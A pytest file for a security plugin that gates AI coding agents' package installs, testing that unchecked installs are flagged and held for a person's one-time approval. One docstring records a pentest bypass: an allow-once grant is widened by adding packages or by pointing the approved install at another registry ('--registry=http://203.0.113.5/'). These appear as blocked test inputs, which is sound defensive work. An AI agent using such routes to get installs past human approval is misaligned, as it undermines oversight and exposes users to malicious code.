"""A package install the verified threat graph could not answer for is never "clean" (FIX-0619).

BB-LINUX-033 and the first minute after each start: while the verified rules were still loading,
or the graph store was slow or down, the package lookup answered nothing and a graph-listed
package installed in Block mode with no finding. Could-not-tell now raises a MEDIUM
``package-unchecked`` finding in every mode (never shared), and in Block mode the person's
``unchecked-packages`` permission (default: ask) holds the install until they allow it once.
"""

from __future__ import annotations

import pytest

from plugins.blackbox import detection
from plugins.blackbox import ruleset as ruleset_mod
from plugins.blackbox.guard import hooks as guard_hooks
from plugins.blackbox.kernel import config as config_mod
from plugins.blackbox.kernel import constants
from plugins.blackbox.kernel import settings as kernel_settings
from plugins.blackbox.ruleset import Ruleset
from plugins.blackbox.ruleset.live.lookup import COULD_NOT_TELL, LookupAnswer
from plugins.blackbox.shields.files.sandbox.permissions import answers, grants, requests

INSTALL = {"command": "npm install easy-day-js@1.11.21"}


class SlowStore:
    """A ruleset whose live lookup timed out (the store busy with the first sync)."""

    def dependency_rules(self, candidates):
        return LookupAnswer({}, COULD_NOT_TELL, "the graph store did not answer in time")


@pytest.fixture
def machine(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("BLACKBOX_HOME", str(tmp_path / "bb"))
    state: dict = {}
    monkeypatch.setattr(config_mod, "_blackbox_entry", lambda: state)
    monkeypatch.setattr(kernel_settings, "_persist", lambda updates: state.update(updates) or True)
    loading = Ruleset(context_graph_id="did:dkg:otp/0xverified/1")   # configured, nothing loaded yet
    monkeypatch.setattr(ruleset_mod, "get", lambda cfg=None: loading)
    requests.reset()
    grants.reset()
    yield state
    requests.reset()
    grants.reset()


def _unchecked(findings) -> list:
    return [f for f in findings if f.matched == constants.UNCHECKED_PACKAGE]


def test_a_lookup_that_could_not_tell_is_a_medium_finding_never_clean():
    for rules in (SlowStore(), Ruleset(context_graph_id="did:dkg:otp/0xverified/1")):
        found = _unchecked(detection.detect_dependency("terminal", INSTALL, rules))
        assert len(found) == 1 and found[0].severity == "medium" and not found[0].confirmed
        assert "easy-day-js" in found[0].evidence
    assert _unchecked(detection.detect_dependency("terminal", INSTALL, Ruleset())) == []   # no verified graph configured


def test_block_mode_asks_the_person_and_one_allow_lets_the_same_install_through(machine, monkeypatch):
    monkeypatch.setattr(guard_hooks, "_config", lambda: config_mod.BlackboxConfig(mode="block", report=False, discover=False))
    first = guard_hooks.tool_call_verdict("Bash", INSTALL, cwd="/tmp", agent="claude-code")
    assert first["decision"] == "block" and "allow this install once" in first["message"]
    [asked] = requests.pending()
    assert asked.permission == "unchecked-packages" and asked.agent == "claude-code"
    answers.answer({"id": asked.id, "choice": "once"}, act=lambda request: None)
    again = guard_hooks.tool_call_verdict("Bash", INSTALL, cwd="/tmp", agent="claude-code")
    assert again["decision"] != "block" and any(row["matched"] == constants.UNCHECKED_PACKAGE for row in again["findings"])   # still flagged
    third = guard_hooks.tool_call_verdict("Bash", INSTALL, cwd="/tmp", agent="claude-code")
    assert third["decision"] == "block"   # the grant was for one install


def test_audit_mode_only_flags_and_hermes_is_refused_without_a_question(machine, monkeypatch):
    monkeypatch.setattr(guard_hooks, "_config", lambda: config_mod.BlackboxConfig(mode="audit", report=False, discover=False))
    audit = guard_hooks.tool_call_verdict("Bash", INSTALL, cwd="/tmp", agent="claude-code")
    assert audit["decision"] != "block" and any(row["matched"] == constants.UNCHECKED_PACKAGE for row in audit["findings"])
    monkeypatch.setattr(guard_hooks, "_config", lambda: config_mod.BlackboxConfig(mode="block", report=False, discover=False))
    hermes = guard_hooks.tool_call_verdict("terminal", INSTALL, cwd="/tmp", agent="hermes")
    assert hermes["decision"] == "block" and requests.pending() == []


def test_the_install_broker_says_not_checked_and_installs_it_in_audit_mode():
    """A package-unchecked finding is no threat rule: the broker refuses only when the verdict does,
    and says the graph could not be asked — never "a threat rule lists this package"."""
    from plugins.blackbox.shields.files.sandbox import packages
    from plugins.blackbox.shields.files.sandbox.packages import managers
    from plugins.blackbox.shields.shield_api import ShieldContext
    unchecked = {"identifier": "blackbox:package-unchecked", "matched": constants.UNCHECKED_PACKAGE,
                 "source": constants.UNCHECKED_PACKAGE, "category": "dependency"}
    request = managers.parse("npm", ["install", "-g", "is-odd"])

    def broker(decision: str) -> str:
        verdict = {"decision": decision, "findings": [unchecked], "blocked": [unchecked["identifier"]] if decision else []}
        context = ShieldContext(network_indicators=lambda: None, ask_assistant=lambda message: None,
                                tool_call_verdict=lambda tool, args, agent="": verdict)
        return packages._threat_check(context, request)()

    assert broker("") == ""   # Audit mode: flagged by the hook, installed
    refused = broker("block")
    assert "could not check" in refused and "threat rule lists" not in refused


def test_an_allow_once_covers_exactly_the_command_the_person_saw(machine, monkeypatch):
    """Pentest 2026-12-03 (FIX-0638): the grant was keyed on the first five packages and no flags, so
    allowing "a1 … a5" let "a1 … a5 easy-day-js" through, and allowing "lodash" let it come from
    another registry. The request now names every package and is bound to the whole command."""
    monkeypatch.setattr(guard_hooks, "_config", lambda: config_mod.BlackboxConfig(mode="block", report=False, discover=False))

    def allow_once(command: str) -> None:
        assert guard_hooks.tool_call_verdict("Bash", {"command": command}, cwd="/tmp", agent="claude-code")["decision"] == "block"
        [asked] = requests.pending()
        answers.answer({"id": asked.id, "choice": "once"}, act=lambda request: None)

    allow_once("npm install a1 a2 a3 a4 a5")
    wider = guard_hooks.tool_call_verdict("Bash", {"command": "npm install a1 a2 a3 a4 a5 easy-day-js"}, cwd="/tmp", agent="claude-code")
    assert wider["decision"] == "block"
    requests.reset()
    allow_once("npm install lodash")
    elsewhere = guard_hooks.tool_call_verdict("Bash", {"command": "npm install lodash --registry=http://203.0.113.5/"}, cwd="/tmp",
                                              agent="claude-code")
    assert elsewhere["decision"] == "block"
    same = guard_hooks.tool_call_verdict("Bash", {"command": "npm install lodash"}, cwd="/tmp", agent="claude-code")
    assert same["decision"] != "block"   # the exact command the person allowed, once
